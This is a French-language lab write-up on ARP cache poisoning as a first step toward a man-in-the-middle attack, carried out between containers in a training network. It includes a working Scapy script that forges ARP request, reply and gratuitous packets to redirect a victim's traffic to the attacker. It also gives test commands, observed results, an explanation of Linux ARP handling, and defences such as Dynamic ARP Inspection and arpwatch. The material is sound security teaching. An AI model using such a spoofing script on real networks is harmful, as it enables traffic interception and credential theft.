# Exercice 1 · ARP cache poisoning, puis MITM

## Task 1 : la variante A (request) à fond ; B (reply) et C (gratuitous ARP) : essayez et notez ce que vous observez

### Adresses du labo (relevées avec `ip addr`)

| Rôle            | Conteneur       | IP          | MAC                 |
|-----------------|-----------------|-------------|---------------------|
| A — victime     | `A-10.9.0.5`    | 10.9.0.5    | `3e:0c:73:b4:22:ac` |
| B — victime     | `B-10.9.0.6`    | 10.9.0.6    | `16:0f:f1:26:ae:54` |
| M — attaquant   | `M-10.9.0.105`  | 10.9.0.105  | `c2:02:35:a7:0c:96` |

**But :** empoisonner le cache de A pour que `10.9.0.6` (IP de B) pointe vers la MAC de M.
**Réussi quand :** `arp -n` sur A affiche la MAC de M en face de 10.9.0.6.

### État "avant" (cache sain)

- Sur A : `10.9.0.6 → 16:0f:f1:26:ae:54` (vraie MAC de B) ✅ capture
- Sur B : `10.9.0.5 → 3e:0c:73:b4:22:ac` (vraie MAC de A)

### Script d'attaque (sur M) — `poison.py`

```python
#!/usr/bin/env python3
import sys
from scapy.all import *

IP_A, MAC_A = "10.9.0.5", "3e:0c:73:b4:22:ac"
IP_B, MAC_B = "10.9.0.6", "16:0f:f1:26:ae:54"
IP_M, MAC_M = "10.9.0.105", "c2:02:35:a7:0c:96"

mode = sys.argv[1] if len(sys.argv) > 1 else "request"

if mode == "request":       # Variante A
    eth = Ether(dst=MAC_A, src=MAC_M)
    arp = ARP(op=1, psrc=IP_B, hwsrc=MAC_M, pdst=IP_A, hwdst=MAC_A)
elif mode == "reply":       # Variante B
    eth = Ether(dst=MAC_A, src=MAC_M)
    arp = ARP(op=2, psrc=IP_B, hwsrc=MAC_M, pdst=IP_A, hwdst=MAC_A)
elif mode == "gratuitous":  # Variante C
    eth = Ether(dst="ff:ff:ff:ff:ff:ff", src=MAC_M)
    arp = ARP(op=2, psrc=IP_B, hwsrc=MAC_M, pdst=IP_B, hwdst="ff:ff:ff:ff:ff:ff")

sendp(eth/arp)
print(f"[+] Paquet '{mode}' envoyé : 10.9.0.6 = {MAC_M}")
```

Usage (root dans M) : `python3 poison.py request` | `reply` | `gratuitous`

### Variante A — request (avant / après)

À gauche A, à droite M. Avant : `10.9.0.6 → 16:0f:f1:26:ae:54` (vrai B). Après `poison.py request` : `10.9.0.6 → c2:02:35:a7:0c:96` (M). ✅

<img width="820" alt="request avant/apres" src="https://github.com/user-attachments/assets/b32f0439-77a6-46b6-b71e-839913df01cc" />

### Protocole de test (chaque variante × 2 situations)

Pour chaque variante, tester les deux cas et noter le résultat avec `arp -n` sur A.

```bash
# CAS 1 — A ne connaît PAS B (ne pas pinguer avant !)
# sur A :
arp -d 10.9.0.6 ; arp -n         # plus d'entrée pour 10.9.0.6
# sur M :
python3 poison.py reply          # (puis gratuitous)
# sur A :
arp -n                           # l'entrée a-t-elle été créée ? (normalement NON)

# CAS 2 — A connaît déjà B
# sur A :
arp -d 10.9.0.6 ; ping -c1 10.9.0.6 ; arp -n   # vraie MAC de B présente
# sur M :
python3 poison.py reply          # (puis gratuitous)
# sur A :
arp -n                           # écrasée vers MAC_M ? (normalement OUI)
```

> ⚠️ Piège : le `ping` recrée une entrée légitime (vrai B). Pour le **Cas 1**, ne
> jamais pinguer avant l'attaque, sinon on teste en réalité le Cas 2.
> Rappel syntaxe : `arp -d` seul → `need host name` ; toujours `arp -d 10.9.0.6`.

<img width="820" alt="tests reply / gratuitous" src="https://github.com/user-attachments/assets/feaaa013-ac4f-4db3-aa11-a50ba8694a00" />
<img width="820" alt="cas 2 reply ecrase l'entree" src="https://github.com/user-attachments/assets/3bdba884-2ff1-4460-a140-09c13066c771" />
<img width="820" alt="variante gratuitous envoyee depuis M" src="https://github.com/user-attachments/assets/4b2dd131-aba4-4a71-802c-a74860de91fb" />

### Résultats observés

| Variante        | Cas 1 (pas d'entrée) | Cas 2 (entrée existante) |
|-----------------|----------------------|--------------------------|
| A — request     | ✅ entrée créée → M   | ✅ entrée écrasée → M     |
| B — reply       | ❌ ignorée            | ✅ entrée écrasée → M     |
| C — gratuitous  | ❌ ignorée            | ✅ entrée écrasée → M     |

### Explication (point d'examen)

Une **request** adressée à A pousse A à mémoriser l'expéditeur (il va devoir lui
répondre) → elle **crée** l'entrée. Une **reply** non sollicitée est traitée avec
méfiance (`arp_accept=0`) : Linux **met à jour** une entrée existante mais **n'en
crée pas** → elle ne marche que si A connaissait déjà B. D'où : la request est
l'arme fiable, la reply/gratuitous dépendent de l'état du cache.

## Défenses — « Qu'est-ce qui aurait tout rendu inutile ? » (STOP 2 : la défense)

| Axe         | Contre-mesure                                                                                 |
|-------------|-----------------------------------------------------------------------------------------------|
| **Chiffrer** | SSH, TLS : au milieu, l'attaquant ne lit plus et ne peut rien modifier sans être vu. *(cours de crypto)* |
| **Empêcher** | Sur le poste : MAC de la passerelle en **entrée ARP statique**, interdire les gratuitous ARP. Côté switch : **DAI** (Dynamic ARP Inspection) + DHCP snooping, port security, VLAN. *(cours de Samuel)* |
| **Détecter** | Une IP qui change de MAC, une rafale d'ARP non sollicités → **arpwatch**, IDS.                 |

Lien avec le cadre : chiffrer casse la *Collection/Credential Access* (l'attaquant
reste au milieu mais ne tire rien), empêcher coupe l'attaque à la racine, détecter
limite sa durée de vie.

## Classement ATT&CK & CIA
- **T1557.002** ARP Cache Poisoning · **T1040** Network Sniffing
- Tactiques : Credential Access, Collection
- Pilier CIA menacé : **Confidentialité** (on se met en position d'écouter) → brique du MITM (Task 2).